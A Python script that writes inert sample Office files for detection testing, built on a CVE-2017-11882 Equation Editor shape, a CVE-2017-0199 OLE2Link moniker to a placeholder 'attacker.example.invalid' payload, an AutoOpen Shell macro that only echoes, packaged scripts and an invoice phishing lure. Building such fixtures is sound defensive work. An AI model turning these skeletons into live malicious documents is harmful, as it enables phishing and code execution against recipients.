#!/usr/bin/env python3
# scripts/misc/generate_ole_embedding_examples.py — inert samples for
# embedded OLE objects in Office documents:
#
#   examples/office/ole-objects.doc    Word 97-2003: ObjectPool storages with
#                                      a packaged .vbs and an Equation
#                                      Editor object (CVE-2017-11882 shape)
#   examples/office/ole-objects.docx   word/embeddings/: a packaged .hta,
#                                      an Equation Editor object, and an
#                                      OLE2Link URL moniker (CVE-2017-0199)
#   examples/office/ole-objects.ppt    PowerPoint 97-2003: zlib ExOleObjStg
#                                      records holding the VBA project
#                                      (AutoOpen + Shell) and a packaged .js
#
# Nothing here runs: scripts only echo, the "font name" is ASCII filler,
# and every host is .invalid. Output is deterministic (fixed zip dates,
# zlib level 9).
#
# Run from the repo root:
#     python scripts/misc/generate_ole_embedding_examples.py
import io, pathlib, struct, sys, uuid, zipfile, zlib

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parent.parent
OUT = ROOT / 'examples' / 'office'
sys.path.insert(0, str(HERE))
import vba_project_writer  # noqa: E402
from vba_project_writer import _cfb, NO_STREAM  # noqa: E402

EQUATION_CLSID = '0002CE02-0000-0000-C000-000000000046'
PACKAGE_CLSID = '0003000C-0000-0000-C000-000000000046'
STDOLELINK_CLSID = '00000300-0000-0000-C000-000000000046'
URL_MONIKER_CLSID = '79EAC9E0-BAF9-11CE-8C82-00AA004BA90B'


# ── Compound files ──────────────────────────────────────────────────────────

def cfb_tree(children, root_clsid=None) -> bytes:
    """children: [(name, bytes)] for streams, [(name, [children], clsid)]
    for storages. Siblings chain through the right-sibling pointer."""
    entries = [['Root Entry', 5, b'', NO_STREAM, NO_STREAM]]
    clsids = {0: root_clsid}

    def add(items):
        first = len(entries)
        idxs = []
        for it in items:
            idxs.append(len(entries))
            entries.append([it[0], 2 if isinstance(it[1], bytes) else 1, it[1] if isinstance(it[1], bytes) else b'', NO_STREAM, NO_STREAM])
            if not isinstance(it[1], bytes):
                clsids[idxs[-1]] = it[2] if len(it) > 2 else None
        for a, b in zip(idxs, idxs[1:]):
            entries[a][4] = b
        for i, it in zip(idxs, items):
            if not isinstance(it[1], bytes) and it[1]:
                entries[i][3] = add(it[1])
        return first

    entries[0][3] = add(children)
    out = bytearray(_cfb([tuple(e) for e in entries]))
    for k, c in clsids.items():
        if c:
            o = 1024 + k * 128 + 80          # directory starts at sector 1
            out[o:o + 16] = uuid.UUID(c).bytes_le
    return bytes(out)


def lpas(s: str) -> bytes:
    b = s.encode('latin-1') + b'\0'
    return struct.pack('<I', len(b)) + b


def compobj(user_type: str, prog_id: str) -> bytes:
    return (struct.pack('<II', 0xFFFE0001, 0x00000A03) + b'\xff' * 4 + b'\0' * 16
            + lpas(user_type) + struct.pack('<I', 0) + lpas(prog_id))


OLE_STREAM = struct.pack('<IIIII', 0x02000001, 0, 0, 0, 0)


def ole10native(name: str, body: bytes) -> bytes:
    src = f'C:\\Users\\Public\\Documents\\{name}\0'.encode('latin-1')
    tmp = f'C:\\Users\\Public\\AppData\\Local\\Temp\\{name}\0'.encode('latin-1')
    inner = (struct.pack('<H', 2) + name.encode('latin-1') + b'\0' + src
             + struct.pack('<II', 0x00030000, len(tmp)) + tmp + struct.pack('<I', len(body)) + body)
    return struct.pack('<I', len(inner)) + inner


def package_streams(name: str, body: bytes):
    return [('\x01CompObj', compobj('OLE Package', 'Package')),
            ('\x01Ole', OLE_STREAM),
            ('\x01Ole10Native', ole10native(name, body))]


def equation_streams():
    mtef = bytes([3, 1, 1, 3, 10, 0x0A, 0x01, 0x08, 0x5A, 0x5A]) + b'LOUPE-INERT-SAMPLE-FONT-NAME-OVERFLOW-PADDING\0'
    hdr = struct.pack('<HIHIIIII', 0x1C, 0x00020000, 0xC2C3, len(mtef), 0, 0, 0, 0)
    return [('\x01CompObj', compobj('Microsoft Equation 3.0', 'Equation.3')),
            ('Equation Native', hdr + mtef)]


def ole2link_streams(url: str):
    moniker = uuid.UUID(URL_MONIKER_CLSID).bytes_le + struct.pack('<I', (len(url) + 1) * 2) + (url + '\0').encode('utf-16-le')
    return [('\x01Ole', struct.pack('<IIIII', 0x02000001, 1, 0, 0, len(moniker)) + moniker)]


VBS = b'\' Loupe sample: inert.\r\nWScript.Echo "This packaged script does nothing."\r\n'
HTA = b'<html><head><title>Loupe sample</title></head><body>Inert packaged HTA.</body></html>\r\n'
JS = b'// Loupe sample: inert.\r\nWScript.Echo("This packaged script does nothing.");\r\n'


# ── .doc ────────────────────────────────────────────────────────────────────

def word_document(text: str) -> bytes:
    fib = bytearray(0x200)
    struct.pack_into('<HH', fib, 0, 0xA5EC, 0x00C1)
    return bytes(fib) + (text + '\r').encode('utf-16-le')


def make_doc() -> bytes:
    return cfb_tree([
        ('WordDocument', word_document('Invoice attached. Double-click the icon to open it.')),
        ('1Table', b'\0' * 64),
        ('ObjectPool', [
            ('_1593012345', package_streams('invoice.vbs', VBS), PACKAGE_CLSID),
            ('_1593012346', equation_streams(), EQUATION_CLSID),
        ]),
    ])


# ── .docx ───────────────────────────────────────────────────────────────────

W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main'
R = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'
OLE_REL = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject'


def make_docx() -> bytes:
    objs = [('oleObject1.bin', 'Package', cfb_tree(package_streams('invoice.hta', HTA), PACKAGE_CLSID)),
            ('oleObject2.bin', 'Equation.3', cfb_tree(equation_streams(), EQUATION_CLSID)),
            ('oleObject3.bin', 'Word.Document.8', cfb_tree(ole2link_streams('http://attacker.example.invalid/payload.rtf'), STDOLELINK_CLSID))]
    runs = ''.join(
        f'<w:p><w:r><w:object><o:OLEObject xmlns:o="urn:schemas-microsoft-com:office:office" Type="Embed" ProgID="{prog}" r:id="rIdOle{i + 1}"/></w:object></w:r></w:p>'
        for i, (_, prog, _) in enumerate(objs))
    document = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                f'<w:document xmlns:w="{W}" xmlns:r="{R}"><w:body>'
                f'<w:p><w:r><w:t>Invoice attached. Double-click the icon to open it.</w:t></w:r></w:p>{runs}'
                f'</w:body></w:document>')
    rels = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            + ''.join(f'<Relationship Id="rIdOle{i + 1}" Type="{OLE_REL}" Target="embeddings/{n}"/>' for i, (n, _, _) in enumerate(objs))
            + '</Relationships>')
    ctypes = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
              '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
              '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
              '<Default Extension="xml" ContentType="application/xml"/>'
              '<Default Extension="bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/>'
              '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
              '</Types>')
    root_rels = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                 '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                 '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
                 '</Relationships>')
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        def put(name, data):
            zi = zipfile.ZipInfo(name, date_time=(2024, 1, 1, 0, 0, 0))
            zi.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(zi, data)
        put('[Content_Types].xml', ctypes)
        put('_rels/.rels', root_rels)
        put('word/document.xml', document)
        put('word/_rels/document.xml.rels', rels)
        for n, _, data in objs:
            put('word/embeddings/' + n, data)
    return buf.getvalue()


# ── .ppt ────────────────────────────────────────────────────────────────────

def ex_ole_obj_stg(storage: bytes) -> bytes:
    body = struct.pack('<I', len(storage)) + zlib.compress(storage, 9)
    return struct.pack('<HHI', 0x0010, 0x1011, len(body)) + body   # recInstance 1 = compressed


def make_ppt() -> bytes:
    src = ('Attribute VB_Name = "Module1"\r\n'
           'Sub AutoOpen()\r\n'
           '    \' Loupe sample: inert. The command only echoes.\r\n'
           '    Shell "cmd.exe /c echo Loupe sample", vbHide\r\n'
           'End Sub\r\n')
    vba = vba_project_writer.build([{'name': 'Module1', 'source': src,
                                     'pcode': vba_project_writer.pcode_with_strings('cmd.exe /c echo Loupe sample')}])
    pkg = cfb_tree(package_streams('update.js', JS), PACKAGE_CLSID)
    doc = ex_ole_obj_stg(vba) + ex_ole_obj_stg(pkg)
    current_user = struct.pack('<IIIHHHBB', 0x14, 0xE391C05F, 0, 0, 0x03F4, 3, 0, 0)
    return cfb_tree([('PowerPoint Document', doc), ('Current User', current_user)])


def main() -> None:
    for name, data in (('ole-objects.doc', make_doc()), ('ole-objects.docx', make_docx()), ('ole-objects.ppt', make_ppt())):
        (OUT / name).write_bytes(data)
        sys.stdout.write(f'Wrote {OUT / name}  ({len(data)} bytes)\n')


if __name__ == '__main__':
    main()
